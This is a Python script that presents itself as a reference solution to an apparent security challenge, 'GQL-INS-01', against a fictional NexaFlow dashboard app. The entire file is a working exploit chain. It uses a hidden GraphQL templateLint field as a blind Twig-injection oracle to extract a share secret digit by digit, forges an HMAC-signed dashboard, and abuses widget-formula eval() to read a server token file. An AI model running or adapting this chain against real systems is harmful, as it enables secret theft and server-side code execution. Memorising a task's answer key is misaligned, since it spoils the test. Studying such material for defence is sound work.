#!/usr/bin/env python3
"""GQL-INS-01 Shared dashboards: a lint oracle to widget formulas. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

The chain:
1. GraphQL  Introspection lists templateLint(body:) { ok }, which the Developers page leaves out. It renders a
            dashboard caption in Twig's sandbox with strict variables and answers only ok. The policy allows every
            getter of the tenant's classes, so tenant.sharing.shareSecret is readable:
            {% if <condition> %}{{ nosuch }}{% endif %} is ok: false exactly when the condition holds. Twig's
            "starts with" tests a prefix, and 16 aliased checks a query (20 allowed) find one hex digit.
2. page     Reports -> Shared dashboards: a definition signed with HMAC-SHA256 under the share secret is imported
            as signed, and signed dashboards keep their formulas.
3. GraphQL  sharedDashboard(id:) calculates a signed dashboard's widgets with eval(): file_get_contents() reads
            the node token.
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 1).
"""
from __future__ import annotations

import argparse
import hashlib
import hmac
import html
import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

GRAPHQL = "/graphql"
PAGE = "/reports/shared-dashboards"
HEX = "0123456789abcdef"
SECRET_LENGTH = 20
TOKEN_FILE = "/srv/worker/secrets/node-token"
TOKEN_RE = re.compile(r"\b[0-9a-f]{32}\b")
SECRET = "tenant.sharing.shareSecret"
FORMULA = f"trim(file_get_contents('{TOKEN_FILE}'))"


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        try:
            return json.loads(self.text) if self.text else None
        except ValueError:
            return None


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()

    def graphql(self, query: str, variables: dict | None = None) -> Response:
        body = json.dumps({"query": query, **({"variables": variables} if variables else {})}).encode()
        req = urllib.request.Request(self.base + GRAPHQL, data=body, method="POST", headers={
            "X-API-Key": self.key, "Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(req, timeout=120) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def lint(nf: NexaFlow, captions: dict[str, str]) -> dict[str, bool]:
    """Aliased templateLint checks in one query: alias -> ok."""
    query = "{ " + " ".join(f"{alias}: templateLint(body: {json.dumps(body)}) {{ ok }}"
                            for alias, body in captions.items()) + " }"
    doc = nf.graphql(query).json() or {}
    if doc.get("errors") or not doc.get("data"):
        raise Blocked(f"step 1: templateLint failed ({json.dumps(doc)[:300]})")
    return {alias: value["ok"] for alias, value in doc["data"].items()}


def holds(condition: str) -> str:
    """A caption that fails (ok: false) exactly when the condition holds."""
    return "{% if " + condition + " %}{{ nosuch }}{% endif %}"


def step1_share_secret(nf: NexaFlow) -> str:
    doc = nf.graphql('{ __type(name: "Query") { fields { name } } }').json() or {}
    developers = nf.page("/developers")
    hidden = [f["name"] for f in doc["data"]["__type"]["fields"] if f["name"] not in developers]
    print(f"[1] report builder fields the Developers page does not mention: {hidden}")
    calibration = lint(nf, {"title": "{{ widget.title }}: {{ widget.value|number_format(1) }}",
                            "undefined": "{{ nosuch }}", "true": holds("1 == 1"), "false": holds("1 == 2"),
                            "secret": holds(f"{SECRET} is defined"),
                            "length": holds(f"{SECRET}|length == {SECRET_LENGTH}")})
    print(f"    calibration: {calibration}")
    if not (calibration["title"] and not calibration["undefined"] and not calibration["true"] and calibration["false"]):
        raise Blocked("step 1: the caption check does not follow strict variables")
    if calibration["secret"] or calibration["length"]:
        raise Blocked("step 1: the captions cannot read the share secret (tenant.sharing.shareSecret is not defined)")
    found, started = "", time.time()
    for position in range(SECRET_LENGTH):
        answers = lint(nf, {f"h{c}": holds(f"{SECRET} starts with '{found + c}'") for c in HEX})
        hits = [alias[1:] for alias, ok in answers.items() if not ok]
        if len(hits) != 1:
            raise Blocked(f"step 1: position {position + 1} matched {hits!r}")
        found += hits[0]
    if lint(nf, {"confirm": holds(f"{SECRET} == '{found}'")})["confirm"]:
        raise Blocked(f"step 1: the extracted value {found} does not match")
    print(f"[1] share secret {found} ({SECRET_LENGTH} queries of 16 aliased captions, {time.time() - started:.1f} s)")
    return found


def definition() -> str:
    return json.dumps({"title": "Collections", "widgets": [
        {"title": "Overdue share", "formula": "round({overdue_total} / {invoice_total} * 100, 1)", "format": "percent"},
        {"title": "Node", "formula": FORMULA, "format": "number"}]})


def step2_signed_import(nf: NexaFlow, secret: str) -> str:
    text = definition()
    signature = hmac.new(secret.encode(), text.encode(), hashlib.sha256).hexdigest()
    status, page = nf.post_form(PAGE, {"name": "Collections (finance BI)", "definition": text, "signature": signature})
    match = re.search(r"imported as (dsh_[0-9a-f]{8}) \((signed|unsigned)", page)
    if not match or match.group(2) != "signed":
        error = re.search(r'class="flash flash-error"[^>]*>(.*?)</', page, re.S)
        raise Blocked(f"step 2: the dashboard was not imported as signed ({status}: "
                      f"{html.unescape(error.group(1)).strip() if error else 'no answer'})")
    print(f"[2] Reports → Shared dashboards: {match.group(1)} imported with signature {signature[:16]}… (signed)")
    return match.group(1)


def view(nf: NexaFlow, dashboard_id: str) -> Response:
    return nf.graphql("query D($id: ID!) { sharedDashboard(id: $id) { id name signed widgets { title format value } } }",
                      {"id": dashboard_id})


def step3_node_token(nf: NexaFlow, dashboard_id: str) -> str:
    r = view(nf, dashboard_id)
    doc = r.json() or {}
    dashboard = (doc.get("data") or {}).get("sharedDashboard")
    values = [str(w.get("value")) for w in (dashboard or {}).get("widgets", [])]
    token = next((m.group(0) for m in map(TOKEN_RE.search, values) if m), None)
    if not token:
        error = (doc.get("errors") or [{}])[0].get("message", r.text[:200])
        raise Blocked(f"step 3: the dashboard did not return the node token ({error})")
    print(f"[3] sharedDashboard({dashboard_id}): {json.dumps(dashboard)}")
    return token


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")
    secret = step1_share_secret(nf)
    dashboard_id = step2_signed_import(nf, secret)
    return step3_node_token(nf, dashboard_id)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="leo.martins")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the dashboard service's node token is {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
